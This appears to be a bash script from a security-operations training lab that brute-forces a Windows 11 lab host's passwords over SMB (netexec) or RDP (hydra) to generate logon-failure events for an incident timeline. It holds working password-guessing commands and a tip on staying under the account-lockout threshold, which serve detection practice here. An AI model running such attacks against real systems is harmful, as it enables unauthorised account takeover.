#!/usr/bin/env bash
# T1110.001 Password guessing against win11-victim from Kali (lab only).
#
# Usage: ./bruteforce.sh [target_ip] [username] [method]
#   target_ip  default 10.10.10.20
#   username   default labuser
#   method     nxc (SMB, default) | hydra-rdp
#
# Produces a burst of Security 4625 (LogonType 3) events, then a 4624 if the correct
# password is in wordlist.txt. Windows 11 locks an account after 10 bad attempts in
# 10 minutes by default, so keep fewer than 10 wrong passwords before the right one.
set -euo pipefail
TARGET="${1:-10.10.10.20}"
USER_NAME="${2:-labuser}"
METHOD="${3:-nxc}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WORDLIST="$(mktemp)"
trap 'rm -f "$WORDLIST"' EXIT
grep -v '^\s*#' "$HERE/wordlist.txt" | sed '/^\s*$/d' > "$WORDLIST"

case "$TARGET" in
  10.10.10.*) ;;
  *) echo "Refusing: $TARGET is not on the soclab network (10.10.10.0/24)"; exit 1 ;;
esac

echo "[*] $(date -u +%FT%TZ) start brute force $METHOD -> $USER_NAME@$TARGET ($(wc -l < "$WORDLIST") passwords)"
case "$METHOD" in
  nxc)
    command -v nxc >/dev/null || { echo "install with: sudo apt install netexec"; exit 1; }
    nxc smb "$TARGET" -u "$USER_NAME" -p "$WORDLIST" --local-auth
    ;;
  hydra-rdp)
    hydra -t 1 -W 1 -V -l "$USER_NAME" -P "$WORDLIST" "rdp://$TARGET"
    ;;
  *) echo "unknown method $METHOD"; exit 1 ;;
esac
echo "[*] $(date -u +%FT%TZ) done. Note these times for the incident timeline."
